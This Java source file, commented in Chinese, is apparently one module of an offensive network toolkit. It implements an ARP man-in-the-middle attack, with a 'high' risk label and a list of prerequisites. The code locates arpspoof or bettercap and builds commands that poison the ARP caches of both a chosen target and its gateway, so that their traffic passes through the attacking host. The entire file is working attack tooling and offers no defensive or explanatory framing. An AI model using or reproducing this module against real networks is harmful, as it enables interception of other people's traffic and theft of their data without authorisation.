package com.netdpi.offense;

import java.io.IOException;
import java.util.ArrayList;
import java.util.List;
import java.util.Map;

/** ARP 中间人：双向投毒，把本机插到目标与网关之间（需要 IP 转发已开启）。 */
final class ArpMitmModule extends ProcessModule {

    @Override
    public String id() {
        return "arp-mitm";
    }

    @Override
    public String name() {
        return "ARP 中间人（流量牵引）";
    }

    @Override
    public String risk() {
        return "high";
    }

    @Override
    public String requires() {
        return "管理员权限 + 同一二层网段 + arpspoof（或 bettercap）+ 已开启 ip_forward";
    }

    @Override
    protected List<String> toolCandidates() {
        return List.of("/usr/sbin/arpspoof", "/usr/bin/arpspoof", "/opt/homebrew/bin/arpspoof",
                "C:\\Program Files\\bettercap\\bettercap.exe");
    }

    @Override
    protected List<List<String>> commands(Map<String, String> args) throws IOException {
        String t = tool();
        if (t == null) throw new IOException("未找到 arpspoof/bettercap（可用 -Dnetdpi.tool.arp-mitm 指定路径）");
        String target = args.get("target");
        String gateway = args.get("gateway");
        if (target == null || gateway == null) {
            throw new IOException("需要 target 与 gateway 两个参数");
        }
        String iface = args.getOrDefault("iface", "any");
        List<List<String>> cmds = new ArrayList<>();
        if (t.toLowerCase().endsWith("bettercap.exe")) {
            cmds.add(List.of(t, "-iface", iface, "-eval",
                    "set arp.spoof.targets " + target + "; arp.spoof on"));
            return cmds;
        }
        cmds.add(List.of(t, "-i", iface, "-t", target, gateway));
        cmds.add(List.of(t, "-i", iface, "-t", gateway, target));
        return cmds;
    }
}
